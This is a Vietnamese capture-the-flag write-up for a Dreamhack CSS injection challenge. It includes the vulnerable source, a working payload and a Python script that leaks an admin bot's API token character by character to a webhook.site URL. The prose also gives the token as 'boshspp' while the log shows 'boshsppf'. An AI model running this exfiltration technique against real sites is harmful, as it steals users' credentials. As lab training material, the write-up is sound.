---
{
  title: CSS Injection,
  date: 2026-12-08,
  ctf: Dreamhack,
  category: web,
  difficulty: Gold 4,
  tags: [ CSS Injection, Brute Force, CSS, Source Code Review, Python ]
}
---

# Đề bài 
Exercise: This is an exercise in CSS Injection.

https://dreamhack.io/wargame/challenges/421
# Solution
## Vị trí của flag
Đọc source code trước để nắm được challenge. Đọc `main.py` ta thấy trước hết, flag được nằm trong `/memo` của account `administator`.
```python
# Add admin
execute(
    "INSERT INTO users (username, password, token)"
    "VALUES (:username, :password, :token);",
    {
        "username": ADMIN_USERNAME,
        "password": hashlib.sha256(ADMIN_PASSWORD).hexdigest(),
        "token": token_generate(),
    },
)

adminUid = execute(
    "SELECT * FROM users WHERE username = :username;", {"username": ADMIN_USERNAME}
)

# Add FLAG
execute(
    "INSERT INTO memo (uid, text)" "VALUES (:uid, :text);",
    {"uid": adminUid[0][0], "text": "FLAG is " + FLAG},
)
```
Và ta thấy tại route `/report`, ta kiểm soát được input đưa vào biến `path`, khi đó sẽ có 1 con bot với quyền của admin truy cập vào `path` mà ta gửi đến 
```python
# report
@app.route("/report", methods=["GET", "POST"])
def report():
    if request.method == "POST":
        path = request.form.get("path")
        ...
        if path and path[0] == "/":
            path = path[1:]

        url = f"http://127.0.0.1:8000/{path}"
        if check_url(url):
            flash("success.")
        ...
def check_url(url):
    try:
        service = Service(executable_path="/chromedriver-linux64/chromedriver")
        options = webdriver.ChromeOptions()
        for _ in [
            "headless",
            "window-size=1920x1080",
            "disable-gpu",
            "no-sandbox",
            "disable-dev-shm-usage",
        ]:
            options.add_argument(_)
        driver = webdriver.Chrome(service=service, options=options)
        driver.implicitly_wait(3)
        driver.set_page_load_timeout(3)

        driver_promise = Promise(driver.get("http://127.0.0.1:8000/login"))
        driver_promise.then(
            driver.find_element(By.NAME, "username").send_keys(str(ADMIN_USERNAME))
        )
        driver_promise.then(
            driver.find_element(By.NAME, "password").send_keys(ADMIN_PASSWORD.decode())
        )
        driver_promise = Promise(driver.find_element(By.ID, "submit").click())
        sleep(0.1)
        driver_promise.then(driver.get(url))   # Bot truy cập URL
    ...
```
## Sink còn lại
```
@app.context_processor
def background_color():
    color = request.args.get("color", "white")
    return dict(color=color)
```
![image.png](./image.png)
Thấy chuỗi "white" được dán thẳng vào trong CSS của index
-> [CSS Injection](https://aszx87410.github.io/beyond-xss/en/ch3/css-injection/) 
![2-image.png](./2-image.png)
-> Ta có thể exfil data từ trang mà con bot truy cập vào.

Về lí thuyết thì ta đã giải được challenge này, chỉ việc bruteforce flag ở trang `/memo` cho đến khi gặp kí tự "}", thế nhưng việc ta k hề biết flag có bao nhiêu kí tự và vùng kí tự để bruteforce
## API 
Tại `main.py` vẫn còn các route `API` với điều kiện `@apikey_required`
```python 
def apikey_required(view):
    @wraps(view)
    def wrapped_view(**kwargs):
        apikey = request.headers.get("API-KEY", None)
        token = execute("SELECT * FROM users WHERE token = :token;", {"token": apikey})
        if token:
            request.uid = token[0][0]
            return view(**kwargs)
        return {"code": 401, "message": "Access Denined !"}

    return wrapped_view
```
Mà `token` lại chỉ có 8 kí tự ascii thường nên dễ bruteforce hơn nhiều
```python3
def token_generate():
    while True:
        token = "".join(random.choice(string.ascii_lowercase) for _ in range(8))
        ...
```
## Tìm payload cho CSS Injection 
Trước hết tạo 1 tài khoản thử nghiệm tại `/register:
- username: `test user`
- password: `1`
Khi truy cập `/mypage` thì sẽ có ô `token` là element `input` với id là `InputApitoken`
```html
<input type="text" class="form-control" id="InputApitoken" readonly="" value="qlukmvjg">
```
![3-image.png](./3-image.png) 
Ý tưởng ở đây sẽ là bruteforce từng kí tự của api token, nếu gặp kí tự đúng thì sẽ có thông báo gửi về webhook, ta thêm kí tự đó vào trước rồi tiếp tục bruteforce cho đến khi đủ 8 kí tự.
-> Payload: 
```
/<path>?color=red}body:has(input[id=InputApitoken][value^=<token>]){background:url(https://webhook.site/<UID>?token=<token>)}
```
- `color=` : tham số được server chèn thẳng vào `<style>`, trong rule `body{ background-color: <color>; }`. Chính chỗ chèn này là lỗ hổng CSS Injection.

- `red}` : đóng rule `body{` có sẵn của template để mở một rule CSS mới phía sau. Dấu `}` cuối template sẽ đóng rule mới đó.

- `input[id=InputApitoken][value^=<token>]` : selector kiểm tra API token của admin (hiển thị ở `/mypage` dưới dạng `<input id="InputApitoken" value="...">`) có bắt đầu bằng `<token>` hay không.

- `body:has(...)` : khi điều kiện đúng, CSS được áp lên body -> trigger gửi thông báo về webhook

- `background:url(https://webhook.site/<UID>?token=<token>)` : trình duyệt tải ảnh nền và gửi một request về webhook kèm `<token>` vừa khớp, nhờ đó lộ ra ký tự tiếp theo của token.

:::info
Bot chạy `driver.get(url)` rồi `driver.quit()` ngay. `background-image` chỉ fetch khi element được paint. `body`/`root` paint tức thì → `url()` fire kịp trước khi quit.
-> Dùng `body` vì `body` paint sớm 
:::

Để đảm bảo là payload hoạt động thì ta có thể nhập thẳng như sau trên URL của ta, không cần `/report`
```
http://host3.dreamhack.games:10224/mypage?color=red}body:has(input[id=InputApitoken][value^=qlukmvjg]){background:url(https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df?token=qlukmvjg)}
```
![5-image.png](./5-image.png)
![4-image.png](./4-image.png)
## Exploit
Việc bruteforce từ a đến z cho 8 kí tự ( 26 x 8 = 208 ) thì làm bằng tay sẽ rất tốn thời gian nên ta tạo script để tự động hóa việc khai thác token của admin
```python 
import requests

BASE = "http://host3.dreamhack.games:10224"
WH   = "https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df"


def send_round(prefix):
    """Gui mot vong leak cho prefix da biet."""
    # Ghep 26 rule: moi ky tu a..z mot rule rieng.
    rules = ""
    for c in "abcdefghijklmnopqrstuvwxyz":
        guess = prefix + c
        rules += f"body:has(input[id=InputApitoken][value^={guess}]){{background:url({WH}?token={guess})}}"
    color = "red}" + rules

    # /report khong can dang nhap. Bot tu login admin roi ghe tham URL ta gui.
    path = f"mypage?color={color}"
    requests.post(f"{BASE}/report", data={"path": path}, timeout=120)


def main():
    token = ""
    while len(token) < 8:
        print(f"\n[*] Gui vong voi prefix = '{token}' ...")
        send_round(token)
        print(f"[+] Da gui. Mo webhook: {WH}")
        print(f"    Tim request ?token= moi (dai hon '{token}' 1 ky tu).")
        c = input(f"    Nhap ky tu thu {len(token)+1}: ").strip()
        token += c
        print(f"[+] Token hien tai: {token}")
    print(f"\n[+] TOKEN DAY DU: {token}")


if __name__ == "__main__":
    main()
```
Script này có tác dụng tự động hóa việc bruteforce từng kí tự, kí tự nào có thông báo gửi về webhook thì nhập vào input, script sẽ thêm nó vào prefix rồi tiếp tục vòng mới

![6-image.png](./6-image.png)
![7-image.png](./7-image.png)
...
Sau khi hoàn tất thì thu được token `boshspp`
![8-image.png](./8-image.png)
```
[*] Gui vong voi prefix = '' ...
[+] Da gui. Mo webhook: https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df
    Tim request ?token= moi (dai hon '' 1 ky tu).
    Nhap ky tu thu 1: b
[+] Token hien tai: b

[*] Gui vong voi prefix = 'b' ...
[+] Da gui. Mo webhook: https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df
    Tim request ?token= moi (dai hon 'b' 1 ky tu).
    Nhap ky tu thu 2: o
[+] Token hien tai: bo

[*] Gui vong voi prefix = 'bo' ...
[+] Da gui. Mo webhook: https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df
    Tim request ?token= moi (dai hon 'bo' 1 ky tu).
    Nhap ky tu thu 3: s
[+] Token hien tai: bos

[*] Gui vong voi prefix = 'bos' ...
[+] Da gui. Mo webhook: https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df
    Tim request ?token= moi (dai hon 'bos' 1 ky tu).
    Nhap ky tu thu 4: h
[+] Token hien tai: bosh

[*] Gui vong voi prefix = 'bosh' ...
[+] Da gui. Mo webhook: https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df
    Tim request ?token= moi (dai hon 'bosh' 1 ky tu).
    Nhap ky tu thu 5: s
[+] Token hien tai: boshs

[*] Gui vong voi prefix = 'boshs' ...
[+] Da gui. Mo webhook: https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df
    Tim request ?token= moi (dai hon 'boshs' 1 ky tu).
    Nhap ky tu thu 6: p
[+] Token hien tai: boshsp

[*] Gui vong voi prefix = 'boshsp' ...
[+] Da gui. Mo webhook: https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df
    Tim request ?token= moi (dai hon 'boshsp' 1 ky tu).
    Nhap ky tu thu 7: p
[+] Token hien tai: boshspp

[*] Gui vong voi prefix = 'boshspp' ...
[+] Da gui. Mo webhook: https://webhook.site/82c71a4b-73b3-46d9-b5c4-69b4679056df
    Tim request ?token= moi (dai hon 'boshspp' 1 ky tu).
    Nhap ky tu thu 8: f
[+] Token hien tai: boshsppf

[+] TOKEN DAY DU: boshsppf
```
![9-image.png](./9-image.png)
-> Flag: 
`DH{a036f98c93acba0a04657ec6a6080d0a771a3d24}`
